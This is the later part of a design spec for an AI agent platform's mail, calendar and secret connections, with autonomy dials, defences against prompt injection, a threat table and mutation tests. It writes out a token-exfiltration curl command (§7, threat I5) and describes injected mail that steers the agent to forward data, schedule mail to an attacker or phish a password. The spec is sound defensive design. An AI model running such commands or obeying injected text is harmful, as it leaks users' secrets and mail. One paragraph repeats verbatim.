| **D4 Secrets in improvised commands** (C6–C7) | Placeholders, clean turns only; real values only to an admin-approved script by hash | Placeholders in any turn, with a card per run showing the command ("…even after my agent has read outside content"). Real values for an improvised command with a card per run (C7; admins only in v1, ruling 17; "…my secret itself, in a command I approve each time") | Never a real value without a per-run card; per-run egress to the secret's hosts; the read-only workspace mount; output scrubbed. |
| **D5 Default lifetime of a held value** (C6) | *For this chat* in a private chat, *for this reply* in a shared room; the last choice is remembered | "Save to my connections" as the preselected choice | Values are usable only in the person's own turns, through the resolver. |

Each dial's log is visible to its owner (sent log, run log, step-up log) and audited as `dial-raised` and
`dial-lowered` without values.

### 5b. Task send authorizations (part of D1)

**The case (owner).** "Follow up on my support request with the vendor if there's no reply in the next 3
days." Every send asking is right for mail to other people, and this is an explicit authorization to mail a
third party later, from a scheduled job, without a card at the time. A task send authorization is that
authorization, written down narrowly. It is a sibling of D1's levels, not a level: it covers one task, and it
works at L0.

**Creating one.**
- **Only from the person's own typed message in a clean turn** (§6), in a private chat with the agent. In a
  not-clean turn the tool answers "start a fresh message to set this up".
- The agent calls `propose_task_send(search_terms, condition_days, text, expiry_days?, max_sends?)`. **It never reads the mailbox to do so:** the server finds candidate threads **by code, among
  the person's own sent mail** (last 90 days, matching the terms against the subject and recipients the
  person wrote), so the card shows only owner-authored facts and the turn stays clean.
- **The card** (server-rendered) shows exactly the scope, and the person picks the thread if there are
  several:
  - the recipient address(es): the To of the person's sent message, fixed at creation; no Cc or Bcc;
  - the thread and its subject;
  - the condition: "send only if no reply has arrived in this thread within 3 days";
  - the expiry (default 14 days, at most 60) and the most sends (default 1, at most 5, at least 2 days apart);
  - attachments: none by default (files the person names on the card, shown, are the only option);
  - **the content**: **"send exactly this text"**, shown on the card and approved now. This is the only mode
    in v1 (ruling 20); writing the text fresh at send time is a deferred extension (below).
- **Approval is a tap**, no step-up (Question T1): it is narrower than any connection change and the person
  sees every term. The authorization's terms are sealed with a MAC under a key wrapped by `IKeyWrap` (as the
  fingerprint key is, §1), so an edit after approval, by the agent, a database writer or anyone, is detected
  and nothing is sent.
- The agent's result is fixed text: "Jeff authorized one follow-up to <address> on <date> if there's no
  reply." The third party can't widen it: nothing they send changes any term.

**Firing.** A scheduled job (M2 scheduling; root initiator a job the person owns, so a real `InitiatedBy`,
C2b) checks at the deadline. **Code, not a model, does everything:**
- **The condition is structural:** has the provider thread received any message, since the authorization was
  made, from anyone but the person (by thread id, plus `In-Reply-To`/`References` naming the person's
  messages)? Messages marked `Auto-Submitted` (other than `no`), such as a ticket system's acknowledgement,
  don't count as a reply, and are listed in the notice. **No model reads the third party's mail** at any
  point, so a send that fires on "no reply" has read no untrusted content.
- **If a reply has arrived, nothing is sent**: the authorization ends and the person is told ("they replied;
  here's the thread"). The agent never answers the reply automatically (from a person's mailbox; see below).
- The core sends **the approved text**, in the thread, to the fixed recipients. No model is involved.
- Then: the sent log, a notice to the person after sending, and the count decremented, in one transaction
  with the send record (a restart at the deadline sends once).

**Deferred extension: "write it fresh at send time"** (not in the v1 milestone, ruling 20). Its conditions,
recorded so it can be added without reopening the design: one isolated generation call (no tools, no
history) whose only inputs are the person's instruction as typed, the subject, the recipient address and the
days elapsed, never the thread's received messages; the condition still decided by code; if the inputs can't
be assembled clean, it doesn't fire and the person is asked.

**Person-owned versus agent-owned mailboxes (ruling 19).** Everything in this section is for a **person's**
mailbox: a third party's reply never triggers an automatic reply; it ends the authorization and wakes the
person. From an **agent's own mailbox** (agent-mailbox spec) the agent may hold a conversation with an outside
party; there the keeper's reply dial and that spec's floors govern (authenticated sender, rate limits, loop
and auto-reply protection, sent log, kill switch). **Loop protection and rate limits are floors in both.**

**Floors (at every level of D1):** recipients fixed at creation; no Cc or Bcc additions; attachments none by
default; expiry and count caps; the terms' MAC checked at send time; D1's send caps (30 an hour, 200 a day per
connection) and Pause sending apply, before the send; loop protection (from a person's mailbox, never an
automatic reply to the answer; `Auto-Submitted: auto-generated` on the follow-up); audit rows `task-send-authorized`,
`task-send-fired`, `task-send-skipped` (with the reason: replied, expired, paused, revoked, terms changed)
and `task-send-revoked`, without content.

**Seeing and stopping them.** My agent's autonomy lists every live authorization (recipient, thread,
condition, next check, sends left, expiry) with Revoke; revoking takes effect before the next check.

**Prerequisites** (referenced, not designed here): M2 scheduling for the deadline job; a real `InitiatedBy`
(C2b); C4's send path and D1. **Milestone:** C4b, after C4, gated on M2.

## 6. Prompt injection through a connection

Mail, invites, shared files and other people's messages are written by others.

**Ruling (C-1): clean is defined, taint is the rest.** A turn is **clean** only if everything in its prompt is
the platform prompt, the speaker's own typed messages in this thread, the agent's replies from turns that were
themselves clean, and results of tools declared pure (`current_time`). Anything else makes it not clean, and
the flag is **derived the way `ReadPrivate` is**: from the history (any other person's message; any agent
message from a turn that was not clean), the steps, the compaction summary (which carries a `Clean` flag),
recalled memory, loaded skills, file and workspace reads, sandbox and MCP output, and every connection or
`web_fetch` result. Clean is stored on the turn record for the next turn to read. Most turns that matter will
not be clean; the design assumes so.

- **What a not-clean turn changes:** at dial D4's default, credentialed runs only for an admin-approved
  extension script by content hash, never an improvised command (the raised level allows placeholders with a
  card per run), and no standing rule applies to them; send dial L3 doesn't apply; text and file cards for
  non-catalog hosts are refused; in a turn that has read a connection, every `web_fetch` to a host the speaker
  did not type asks (I-6).
- **The card copy is inverted:** a clean turn's card says "Only your own messages led to this"; other cards
  carry no banner, since nearly all would.
- **Connection read tools never set `ProvidesAddresses`** (I-6), so a link in mail is never a "seen" address
  that `web_fetch` would fetch without asking (today `web_fetch` trusts seen addresses and asks for composed
  ones).
- **The send card (I-7).** Built by the server from the arguments: From, To, **Cc, Bcc, Reply-To**, subject,
  body, attachments; a forward also shows the original's size and attachments. The agent supplies plain text;
  the core generates any HTML part from it, and the agent can't set other headers. A body over 2,000
  characters is collapsed, and **Send is disabled until it is expanded**. **Every recipient not in the
  speaker's own messages in this thread or the account's sent mail is marked "new address"**, whatever its
  source, so an address the injection spelled out in pieces is marked too. Event cards show title, time,
  attendees and the description.
- **Content is data.** Mail bodies arrive inside the untrusted-tool-output wrapping and spill to a file past
  the size limit. Remote images in chat already render only after a tap.
- **Privacy follows the source.** A connection read is scoped `Person(owner)` with the source tag
  `connection:<kind>`, and in v1 runs only where the turn's audience is the owner alone (§7, N-5); a grant
  result is scoped as the member-grants spec says. The turn is then `ReadPrivate`, so its skill writes are refused or narrowed
  (skills §10.1) and a memory retain goes only to the owner's scope (a requirement on the memory adapter). A skill learned from mail stays the owner's
  until they press Share after seeing it (skills §10.7).

## 7. Resolving a connection; the hooks other specs plug into

**The rule (C-2d).** One function, `ConnectionResolver.For(ctx, capability, name?)`, failing closed. In C0–C4
a connection may be used in a turn only if **the turn's root initiator is a person P, or a job P owns, P is
`ctx.Speaker`, the connection's owner is P, and the turn's audience is P alone** (N-5). An optional name or
label from the model only chooses within the speaker's own connections; never an id, address or owner from
arguments, a skill, a note, a message or a tool result. An agent-initiated chain with no person at the root
gets nothing.

- **Shared rooms (ruling, N-5).** A personal connection read is **private-chat-only in v1**: in a room with
  anyone besides the owner the tool answers "I can check your mail in our private chat" (the reader would
  withhold a `Person(owner)` result from the model anyway). The shared-room cases a household needs come with
  member grants (calendar to a room, a lookup on behalf of another member).
- **Jobs** use their owner's connections; jobs depend on M2 scheduling.

**Hooks the core exposes now, so the other specs plug in without reworking it:**
- **A real `InitiatedBy` (C2b, R3-I1).** `TurnContextWire` carries it; the four construction sites set it
  from the turn's origin; **the resolver refuses a context whose chain is missing or not set by the origin**
  (N-4). Tests in C2b.
- **`InitiatorKind.External`** is reserved for an outside principal (agent-mailbox spec). The core refuses any
  context with an external root **and a person as speaker** (R3-C1: in this codebase the speaker is the
  authority for standing rules, workspaces, lists and approvals), so no external turn can ever borrow a
  person's authority by construction. External turns get a non-person principal and their own tool
  allowlist in that spec.
- **The `Grant` shape**: Id, OrgId, ConnectionId, Owner, Grantee (`person`, `room` or `mailbox`), Purpose,
  Mode, ExpiresAt, RevokedAt. The resolver has a slot for three more branches, each requiring the same
  root-initiator check, filled by the specs that own them: a live grant naming P (audience = P alone,
  R3-I2); a live room grant to the turn's room with P a confirmed non-guest member; a live mailbox grant for
  an external root of that mailbox (R3-I12). The core ships none of them; the resolver enforces each
  branch's purpose list itself.
- **The Requests page** (an approval outside the asker's thread) is specified in the member-grants spec; the
  core's bound-link rules (§3c) and request middleware (§3) apply to it.

**Related specs.** `2026-11-15-member-grants-design.md` (a lookup on behalf of another member, calendar
grants; C5a–C5b) and `2026-11-15-agent-mailbox-design.md` (an agent's own mailbox, and the constraints that
keep a later customer-facing mode possible; C8). Both are drafts, not ready for planning, with their own
readiness checklists and parked questions.

**Credentialed sandbox runs (C6 onwards). Ruling (C-3): off until per-run egress exists as its own designed
component.** Dev workspaces §6 is a per-workspace allowlist of package hosts and says it is not a data
barrier; it has no per-run policy, per-secret hosts or mail and ssh ports. So:
- **Per-run egress (designed and built in C6, before any credentialed run):** each run has its own identity on
  the egress transport (the per-workspace socket of dev §6 is the starting point), a host list from the
  catalog entries of the secrets it carries, port 443 only with the TLS server name checked, and nothing else.
  IMAP, SMTP and ssh from a run are out of scope for v1 (the core's own mail tools cover mail).
- **Placeholder mode is the control, and ships first (C6):** a run's variable holds a per-run placeholder;
  the egress proxy, outside the sandbox, swaps in the real value only in request headers to that secret's
  hosts, and blocks an unknown placeholder. The run never holds the secret, scripts still run unchanged for
  bearer and header auth, and a host where attackers also have accounts (`api.github.com`) receives the real
  value only in the auth header of a request the run made, not in a body it chooses.
- **Real-value mode (C7) relies on the approval and says so.** A host is not a tenant: `curl -d "$TOKEN"
  https://api.github.com/gists` reaches an allowed host. Real values go only to admin-approved extension
  scripts by content hash (a changed script asks again); see dial D4 (§5a), parked question P2 and §12a (N-13). This is the ruling's
  "minted per run" path for programs a proxy can't serve, such as a signed request. The egress brief's open
  requirements (TLS termination, DNS, exact catalog hosts, protocols, acting with a placeholder, output files)
  are in §12a (N-14).
- **Every credentialed run mounts the workspace read-only**, private rooms included, with a run-local output
  directory whose files are scrubbed and offered through the existing file output path; nothing a run writes
  persists where a later run has ordinary egress.
- **A one-shot run container** (new sandbox work, sized in C6): the sealed scratch profile plus a tmpfs at
  `/run/meshstead/creds`, created for the run and removed at its end (an MCP server: at its turn's end or 60
  s idle), so no earlier process can read its environment. Values cross to the sandbox in a new
  `RunRequest.Secrets` field, set as the exec's environment, never argv. On one host that link is plain HTTP
  on the compose `sandbox` network: accepted, same kernel, internal network (M-4); a second-host sandbox
  requires TLS.
- Output is scrubbed with the run's minted set and the speaker's held values; a `RunGrant` per run is the
  audit line and kill handle (removing a connection mid-run removes the container). OAuth kinds get a fresh
  access token, never the refresh token.

**Mail and calendar are built-in tools in the core**, not scripts: the token never leaves the core process.

**Mail and calendar are built-in tools in the core**, not scripts: the token never leaves the core process.

## 8. Leak prevention

| Path | Control |
|---|---|
| Tool results (C0) | **New:** every result is scrubbed with `SecretForms.Scrub` before it is stored or prompted (today only arguments are). A multi-pattern matcher replaces per-secret `Replace` loops (M-12). |
| Prompt to the model (C0) | Checked before each provider call; a match is replaced and logged as a count. |
| The scrub set (I-9) | **Per turn, not install-wide:** the speaker's own held values and connection tokens, **every secret the resolver handed out in this turn, whoever owns it** (a grant's token, N-7), circle secrets (provider keys, OAuth client secrets, the sandbox token) and the run's minted set; decrypted for the step and dropped after it. In hosted mode, exact values are matched through a keyed-hash index so a step needs no unwrap per secret (m-9). No install-wide plaintext cache. From a file credential only real secret fields (`private_key`, `client_secret`, a PEM body) and high-entropy lines, so boilerplate never becomes a "secret". A listing failure takes the fail-closed `Unchecked` path. Keyed-hash matching is used where the encoding allows (the exact value). |
| `web_fetch` | Refuses an address carrying anything in the turn's scrub set or shaped like a key (today's rule, wider set). |
| Connection clients | `GuardedConnector`, no redirects, recorded hosts only (§3g); untraced; logging category at Warning; exceptions rethrown scrubbed; provider bodies never echoed. |
| OpenTelemetry | As `Telemetry.cs` today; plus no `[Audit]` member on any connection message and no span tag carrying an address or label. |
| Wolverine and Marten | Ids-only messages; no secret in an event. A test walks every message and event type. |
| Secret routes | §3: header + `Origin` check, JSON bodies, raw reads, no HTTP logging, no echo in ProblemDetails. |
| Proxy hop (M-5) | On an install whose reverse proxy is on another host (APPSVR2's Traefik), the hop to the core is plain HTTP on the LAN; the admin docs say so, and the deployment `doctor` warns in bring-your-own-proxy mode. |
| Browser | Masked fields; never in drafts; cleared after send; the owner sees a fingerprint (§1), never characters of a value. |
| Write-only store | No endpoint, admin page, bundle or command returns a stored secret. Tokens Meshstead verifies should be stored as hashes; **today none are** (M-3): fix when deployment step 8 (rotation) is planned (the sandbox keeps a hash, the core the token; the setup token stored hashed). |

## 9. The UI

**My connections** (each person): one row per connection with provider, label, account, what it allows in
words, status and its fix, last used (when, which agent, a chat link if the viewer may see it), and
Reconnect, Change access, Remove (grants and Requests arrive with the member-grants spec, m-7). **My agent's
autonomy:** each dial (§5a), its level, its log and its pause. *Kept for chats* (C6): held values with chat and
expiry. *Recent use:* 90 days. *Add:* the easy default first, the trade-off in one line.

**Admin → Connections:** per person, counts by kind and status, last use; no addresses, labels, fingerprints
or values. An admin may remove a person's connection ("by <admin> for <owner>", owner notified) and nothing
else. **Admin → Connections setup:** the Google wizard, provider plug-ins, LAN allowlist, the app-password
switch, self-test results. **Admin → System:** key id, recovery key confirmed, backups needing older keys.

**Members are told when an admin changes what their data passes through (I-16):** a model provider's base
address, the circle's OAuth client (which breaks every Google connection), or a provider plug-in.

**Prompts per common task (I-18).** Target: no task a person repeats daily costs more than one tap.

| Task | Prompts | Target |
|---|---|---|
| Connect Fastmail (token on My connections) | paste, step-up | once |
| A member's first Google connect (after admin setup) | Connect, Continue, step-up, account chooser, unverified warning (2 taps), consent | once per person, ≤ 7 taps |
| Agent reads my mail in a private chat | none | 0 |
| Same in a shared room | "ask me in our private chat" | 0 (not offered in v1) |
| Label or archive | card, then "always allow" | 0 after the first |
| Send a reply | one card at the default send dial | 1 per send, or 0 for recipients a raised dial covers (§5a) |
| Agent needs an API key (C6) | one card | 1 per chat with chat lifetime; the last choice is remembered |
| Reconnect after expiry | Reconnect card, consent | rare |

## 10. Threats (STRIDE)

| # | Threat | Example | Controls |
|---|---|---|---|
| S1 | Spoofing the owner | Amanda's turn uses Jeff's Gmail; a skill says "use Jeff's account" | §7 resolver, root initiator on every branch |
| S2 | Spoofing the account | A stolen cookie swaps a member's token for the attacker's mailbox | Action-bound step-up (§5); same-`sub` reconnect; audit and notice |
| S3 | Account takeover by link; OAuth CSRF | Alice gets Bob to finish her Connect | Bound page checks the intended person; state only after Continue; flow cookie; PKCE; `iss` (§3c, §4) |
| S4 | Phishing card | Injected text asks for a bank password | Server-rendered half, catalog hosts, no field for sign-in domains, refusal in not-clean turns, rate limits (§3b, §3d) |
| T1 | Tampering at rest | A database writer moves a blob or edits `Hosts` | Length-prefixed associated data; binding inside the payload (§1) |
| T2 | Tampering with the action | Injected mail sets Bcc or a long tail | Full send card, Send disabled until expanded, new-address marking (§6) |
| T3 | Cross-site submission | A same-site preview page posts a value to an open card | Header + `Origin` check, JSON only, previews on another domain (§3) |
| R1 | Repudiation | "Who sent this?" | `ConnectionAudit`, `ConnectionUse`, "by admin for owner" |
| I1 | Disclosure to the model | A script echoes `$TOKEN` | Placeholders; real values only to approved scripts; output scrubbed (§7, §8) |
| I2 | Telemetry and logs | A token or address in a span or log | §8; capture tests at Trace |
| I3 | Backup | A stolen backup set | No KEK, no DP ring; recovery key elsewhere (§1) |
| I4 | Room members | Mail summarised into the family room | Personal reads private-chat-only (§7); sharing only through member grants |
| I5 | Exfiltration from a run | `curl -d "$TOKEN" https://api.github.com/gists` | Placeholders by default; per-run egress; read-only workspace; real values only to approved scripts (§7) |
| I6 | Transcript | A key pasted into chat | Pre-send check incl. Fastmail and app-password shapes (§3f) |
| I7 | Durable messages | A value in a Wolverine envelope | Ids only; endpoints write the blob (§2) |
| I8 | Cross-person oracle | A member tests a guess against another's password | Paste check and scrub set use only the speaker's own values (§3f, §8) |
| I9 | Core as an SSRF proxy | A connection pointed at `postgres:5432` | `GuardedConnector`, recorded hosts, admin LAN allowlist (§3g) |
| D1 | Lost KEK | Disk dies, no recovery key | Reconnect only (§1) |
| D2 | Expired or revoked grant | Testing-mode 7 days, password change | Daily check, Reconnect card (§4) |
| E1 | Injected send | "Forward the statements to x" | Send asks at the default dial; raised levels only to the owner's own or named addresses, L3 only in clean turns, never with another person's content; new-address marking; send caps; pause (§5a, §6) |
| E7 | Injected text sets up a task send | A vendor's mail asks the agent to schedule mail to an attacker | Created only from the person's typed message in a clean turn; the thread found by code in the person's own sent mail; every term on the card (§5b) |
| T4 | Terms changed after approval | The recipient or text edited before the deadline | Terms MAC checked at send time; no send on mismatch (§5b) |
| E8 | A follow-up conversation loop | The vendor's reply triggers more mail | No automatic reply; a reply ends the authorization and wakes the person (§5b) |
| E6 | A stolen session raises a dial | An attacker sets "always allow" sends | Raising needs an action-bound step-up and acknowledgement; audit and log; lowering is one tap (§5a) |
| E3 | Admin overreach | An admin reads a token | No read path; see residual |
| E4 | Sandbox to store | A run reads another person's secrets | Sandbox holds no keys or ciphertext; only the speaker's minted set |

**Residual, stated in the docs.** Root on a self-hosted box can read the KEK and memory. An app password
grants the whole mailbox at the provider. In real-value mode a run that holds a value can transform it past
the scrubber; the approval and the approved-script rule are the control. **An admin is trusted with more than
"no read path" suggests (I-16):** the model provider's base address receives everything an agent reads from
anyone's mail (the disclosure after the questions); an admin installs provider plug-ins whose token endpoints see codes and
verifiers; an admin can replace the OAuth client (breaking every Google connection) or reissue an invite and
take over a member's sign-in. Each is audited and notified (§9), not prevented.

## 11. Bring your own model key, and password managers

- **A person's own model key** (later): the storage hook only. `SecretBlob.Owner` can be a person and the
  provider record gains an optional owner. Resolution is deferred (prompt head, usage, fallback chains, who
  pays in shared rooms).
- **Import from a password manager** (later): hook now (`Source`: `stored` or `external(sourceConnectionId,
  itemRef)`, an `ISecretSource` interface, values on the minted-per-run path). Build only for scoped
  machine-access products (Bitwarden Secrets Manager, 1Password service accounts, OpenBao/Vault). A personal
  Bitwarden or Vaultwarden vault needs the master password or unlocked vault key to read one item, which is
  every secret the person has, on a server: rejected in favour of the card.

## 12. Milestones

| Step | Contents | Done when |
|---|---|---|
| S1 Spike | §3g's verify list. **Starts now**, beside C0. | Each item confirmed or the wizard changed |
| C0 Scrubbing | Tool-result and prompt scrubbing, the per-turn scrub set, multi-pattern matcher | The leak tests for results pass; no regression in argument scrubbing |
| C1a Store | `SecretBox`, `IKeyWrap` (file), provider-key migration keeping the DP payload one release | A model key round-trips; a rollback reads the old payload |
| C1b Keys for today's install | `keys.sh init/show/rotate`, the bind mount and uid, `backup.sh` without the DP ring and with the `KekId` index, a scripted restore, the exposure bulk action. Replaced later by deployment steps 3–8 (`install`, `doctor`, `backup`/`restore`, `secrets rotate`). | A restore on a fresh host with the recovery key reads a model key; without it, "enter it again"; no backup file holds the KEK |
| C2a Step-up and request checks | §5's design, `StepUpChallenge`, the lost-passkey path (its connection pause lands with C2b); **the request-check middleware on every state-changing route (§3, N-11) and its route-enumeration test, and the web client's header** (R3-I1); the dials page with D2 | An assertion for one action can't confirm another; every non-GET route refuses a cross-site request |
| C2b Connections and mail read | `Connection`, My connections, Admin view, Fastmail token and IMAP app password entered on the page, `GuardedConnector` clients, mail read tools, paste check with D3; **the resolver (owner branch), `TurnContextWire.InitiatedBy` and the refusal of a missing chain or an external root with a person speaker, with their tests** (R3-I1); `ProvidesAddresses` off on reads, source tags, the private-chat-only rule (N-15); C0's scrub set gains connection secrets | A person reads their Fastmail inbox through the agent; the leak suite passes |
| C2c Connect card | `request_connection` (`connect:` only), the bound page, setup links | Connect from chat works on desktop and phone; a link opened by another person is refused |
| C3 Google | Wizard, self-test, flow, refresh, `CheckConnection`, Gmail and Calendar read | S1's findings in; self-test passes on APPSVR2 |
| C4 Acting | organize, send, calendar write, delete; clean derivation; send card; dial D1 | Main design M3 success line |
| C4b Task send authorizations | §5b: `propose_task_send`, the code thread search, the card, the terms MAC, the deadline job, the structural reply check, exact text only (the fresh-text extension is deferred), the autonomy list. **Gated on** M2 scheduling and C2b's `InitiatedBy`. | A follow-up fires once when no reply came, and not at all when one did |
| C5a–C5b, C8 | Member grants; an agent's own mailbox | Their own specs (drafts, not ready for planning) |
| C6 Credentialed runs | Per-run egress (designed first, as its own component), one-shot container, placeholder mode, text and file cards, lifetimes, `RunGrant` | A bearer-token script runs unchanged and its run never holds the token |
| C7 Real values | Real-value mode for admin-approved extension scripts | A script that signs its requests with the value runs only under an approved hash |
| Later (mail ports) | IMAP, SMTP and ssh from a run | An existing IMAP mail script runs unchanged (parked question P2) |
| Later | Password-manager sources, a person's model key, TPM KEK, hosted client, full mail delegation with per-use approval | — |

Fix when the milestone is planned (recorded, not dropped): hashed sandbox and setup tokens (deployment step
8); dev workspaces §7 previews on a separate domain (dev workspaces); the memory adapter's owner-scope retain
(M1d); person removal's cascade (its own design).

### 12a. Open findings, each gated on a milestone (owner: this spec)

Review 2's findings not yet written into the sections above. Each **MUST be resolved in this spec before the
named milestone is planned**; the direction is fixed here so planning starts from it.

| Finding | Gate | Direction |
|---|---|---|
| N-1 What counts as platform text | before C4 | Platform text is fixed strings only. Names, roles, room names and the skill index are data and stay out of the instruction position; a change to them since the speaker last saw them makes the turn not clean. A turn started by a job is never clean. A job, standing rule or skill created in a not-clean turn is marked so and shown that way when its owner confirms it. A message with an attachment is clean only until the attachment is read. |
| N-2 Clean is not derived like `ReadPrivate` | before C4 | Say the three differences: each agent message in the window carries its turn's `Clean` (via `MessageRecord.TurnId` → `TurnRecord.Clean`) and is clean only for the same speaker; every turn, step and summary lacking the field reads **not clean**; the summary carries the flag. Tests `a_summary_built_over_a_mail_read_is_not_clean` (mutation: default the summary flag to clean) and `an_agent_reply_from_a_not_clean_turn_taints_after_its_steps_left_the_window` (mutation: derive from step results only). |
| N-3 Standing organize and calendar rules in not-clean turns; `web_fetch` per turn | before C4 | Key the `web_fetch` rule on derived source tags (`connection:*` or `grant:*` anywhere in the prompt or summary). Suspend organize and calendar-write standing rules in a not-clean turn whose tags include `connection:*`; reword goal 4 to "send, delete, share or run" only if suspension is rejected. |
| N-13 Improvised commands vs approved scripts | before C6 | One rule: §6's (in a not-clean turn, only an admin-approved script by content hash; placeholders for improvised commands only in a clean turn), since a placeholder protects the value, not its use. Add an `ApprovedScript` document (hash, approver, step-up, audit), its admin page, in C6. Non-catalog services: the person, never the model, types the host on the card, checked by `UrlGuard`; or refuse them in v1. Pick one in C6's design. |
| N-14 The C6 egress brief | before C6 | Requirements: (a) the proxy terminates TLS with a per-install CA whose key stays outside the sandbox, trust injected (`SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`, `NODE_EXTRA_CA_CERTS`), real verification upstream, pinned clients documented as failing; (b) the run has no network but the proxy socket and no resolver, the proxy resolves; (c) catalog hosts are exact names, never a wildcard over tenant-named hosts; (d) HTTP/1.1 and HTTP/2 only, no `CONNECT`, no upgrade, no redirect re-sent with a swapped header; (e) a steered run can still **act** with a placeholder on a multi-tenant host (publish a gist as the owner): say so on the card and in §10; (f) output files in real-value mode can carry a transformed value: real-value runs return stdout only. |
| N-15 Milestone coherence | before C2b (and each row's own planning) | C2b's row must name what ships with the first mail read: the resolver, `ProvidesAddresses` off, the `web_fetch` rule, source tags and the private-chat-only rule. C2a's lost-passkey pause needs C2b; C2c's "grant back" on a setup link needs C5a; C0's scrub set holds only today's secrets until C2b. Say so in each row when it is planned. (C7's impossible done-when is already fixed above.) |

### Tests (each with the mutation that turns it red)

Store and keys:
- `two_encryptions_of_one_value_use_different_unwrapped_deks_and_nonces` — reuse one DEK per owner (the test
  unwraps and compares DEKs, not stored bytes).
- `a_blob_fails_to_decrypt_when_any_bound_field_differs` — one case per field, each its own mutation: drop
  org; drop owner kind; drop owner; drop purpose; drop the referencing record id (for a `provider` blob, the
  `StoredProvider` id); drop format; drop version; and on the wrap, drop `KekId` (m-1).
- `associated_data_fields_cannot_shift_across_a_separator` — drive the encoder with raw byte fields chosen to
  collide under joined text; mutation: join with `|` instead of length prefixes (N-16).
- `a_connection_repointed_at_another_owners_blob_resolves_nothing` — build the associated data from the blob
  row (N-8).
- `hosts_edited_in_the_document_are_refused_and_audited` — resolve hosts from the document copy (m-2).
- `the_backup_set_holds_neither_kek_nor_dp_ring` — two mutations: back up the configuration directory
  including `/etc/meshstead/keys`; put `/data/keys` back in the tarball.
- `restore_without_the_recovery_key_marks_secrets_unreadable_and_restores_the_rest` — fail when a `KekId` is
  missing.
- `rotate_rewraps_every_dek_and_keeps_the_old_kek_until_confirmed` — delete the old KEK before the last batch.
- `the_exposure_action_revokes_every_grant_and_marks_every_connection` — rotate only.

Values never escape:
- `after_entry_the_value_is_in_no_table_event_message_log_or_span` — seed a unique value, run the entry flow
  end to end with logs captured **at Trace** and spans in memory, then scan every table in the Marten,
  Identity and Wolverine schemas (envelopes and dead letters included), every event, log line and span
  attribute for the value and its encodings, **and every envelope body captured by a tracked session**
  (handled envelopes leave the tables before a scan, N-16). Mutations, separately: the value in the stream
  event; in the resume message; the request body logged at Debug; a span tag.
- `a_cross_site_post_is_refused` — one case per control, each sending the other two correctly; mutations:
  drop the `Origin` check; accept multipart; drop the header requirement (N-16).
- `every_state_changing_route_has_the_request_check` — enumerate non-GET routes; mutation: register one route
  outside the middleware (N-11).
- `the_agent_is_told_provided_and_never_the_value` — include the value in the result text.
- `only_the_speaker_sees_or_answers_the_card_in_a_shared_room` — set the audience to the room.
- `a_reply_lifetime_value_is_gone_after_every_kind_of_turn_end` — cases completed, failed, timed out, sent
  away, passed, skipped, abandoned, and an expired parked card; mutation: delete only on `TurnCompleted`
  (sweep off) (N-16).
- `a_chat_lifetime_value_is_erased_with_the_chat` — leave held values out of `ThreadEraser`.
- `a_pasted_fastmail_token_or_app_password_is_not_stored` — use today's `KeyShapes` only.
- `the_paste_check_matches_only_the_posters_own_values` — match against all members' values.
- `a_service_account_json_adds_only_its_private_key_to_the_scrub_set` — add every 16+-character line.
- `the_scrub_set_holds_only_the_speakers_and_circle_secrets` — list every connection in the org.
- `a_grant_token_used_in_this_turn_is_in_the_scrub_set` — speaker's own only (N-7; runs from C5a).

Cards, links and step-up:
- `the_card_hosts_come_from_the_catalog_not_the_model` — take hosts from the call's arguments.
- `a_known_name_asked_for_new_hosts_shows_a_card` — attach by name alone.
- `a_text_card_naming_an_oauth_provider_offers_connect_and_no_field` — drop the provider check.
- `a_non_catalog_card_in_a_not_clean_turn_is_refused` — check cleanliness of this turn's steps only.
- `a_value_sent_after_its_turn_ended_is_refused` — check only that the card was unanswered.
- `a_connect_link_opened_by_another_person_is_refused_and_audited` — check only the nonce.
- `no_oauth_state_exists_until_continue` — create the state with the link.
- `oauth_callback_in_the_same_persons_second_browser_is_refused` — drop the flow-cookie check (same person, so
  the person check alone passes).
- `a_setup_link_value_becomes_the_holders_connection` — assign it to the asker.
- `a_step_up_for_one_action_cannot_confirm_another` — omit the action hash from the challenge.
- `adding_or_widening_without_step_up_is_refused` — remove the check from widen.

Resolution, sharing and approvals:
- `a_skill_learned_in_jeffs_inbox_used_in_amandas_turn_reaches_only_her_connection_or_none` (skills §6) —
  resolve by label across the org.
- `a_use_in_an_agent_initiated_chain_resolves_nothing` — run through `ExecuteTool` with a context whose
  `InitiatedBy` has an agent at the root; mutation: drop the root check (N-4, N-16).
- `a_context_without_an_initiator_chain_resolves_nothing` — default a missing chain to `[Person, speaker]`
  (C2b).
- `the_wire_carries_initiated_by` — rebuild the chain as `[Person, speaker]` in `ToContext` (C2b).
- `a_context_with_an_external_root_and_a_person_speaker_is_refused` — accept it (C2b, the R3-C1 hook).
- `a_personal_read_in_a_shared_room_answers_ask_me_privately` — allow the read when the speaker owns it (N-5).
- `a_mail_read_in_an_earlier_turn_leaves_this_turn_not_clean` — derive clean from this turn's steps only.
- `another_persons_message_leaves_the_turn_not_clean` — taint on tool results only.
- `at_the_default_send_dial_send_offers_no_turn_or_standing_allowance` — offer a `TurnKey` or `StandingKey`
  on send at L0 (two cases).
- `raising_a_dial_needs_step_up_and_acknowledgement_and_is_audited` — raise without the step-up; without the
  acknowledgement (two cases).
- `a_card_free_send_with_another_persons_content_asks` — skip the content-ownership check (the D1 floor).
- `send_dial_l3_never_applies_in_a_not_clean_turn` — check the level only.
- `a_standing_send_rule_reaches_only_the_named_addresses` — match by domain.
- `pause_sending_stops_the_next_send` — check the switch when the rule is made.
- `the_step_up_window_never_covers_raising_a_dial_or_a_circle_action` — apply the window to every action (D2).
- `an_exact_held_secret_is_never_sent_as_text_at_any_d3_level` — honour "don't ask me" for exact matches.
- `an_encoded_new_recipient_is_marked_on_the_card` — mark only addresses found verbatim in outside content.
- `send_stays_disabled_until_a_long_body_is_expanded` — enable Send on render.
- `connection_reads_never_provide_addresses` — set `ProvidesAddresses` on mail read.
- `an_admin_sees_counts_and_status_but_no_address_or_fingerprint` — serialise the full `Connection`.

Task send authorizations (§5b):
- `a_reply_in_the_thread_means_no_send_and_the_person_is_told` — skip the reply check.
- `an_auto_acknowledgement_does_not_count_as_a_reply` — count every message.
- `the_condition_is_checked_without_any_model_call` — check it with a model reading the thread.
- `a_recipient_edited_after_approval_means_no_send` — check expiry and count but not the terms MAC.
- `a_cc_or_attachment_added_after_approval_means_no_send` — send with the draft's current headers.
- `an_expired_authorization_does_not_send` — compare the expiry with the creation date.
- `an_exhausted_count_does_not_send` — allow one more send (`<=`).
- `an_authorization_proposed_in_a_not_clean_turn_is_refused` — skip the clean check.
- `the_thread_is_found_by_code_in_the_persons_sent_mail` — accept a thread id from the model.
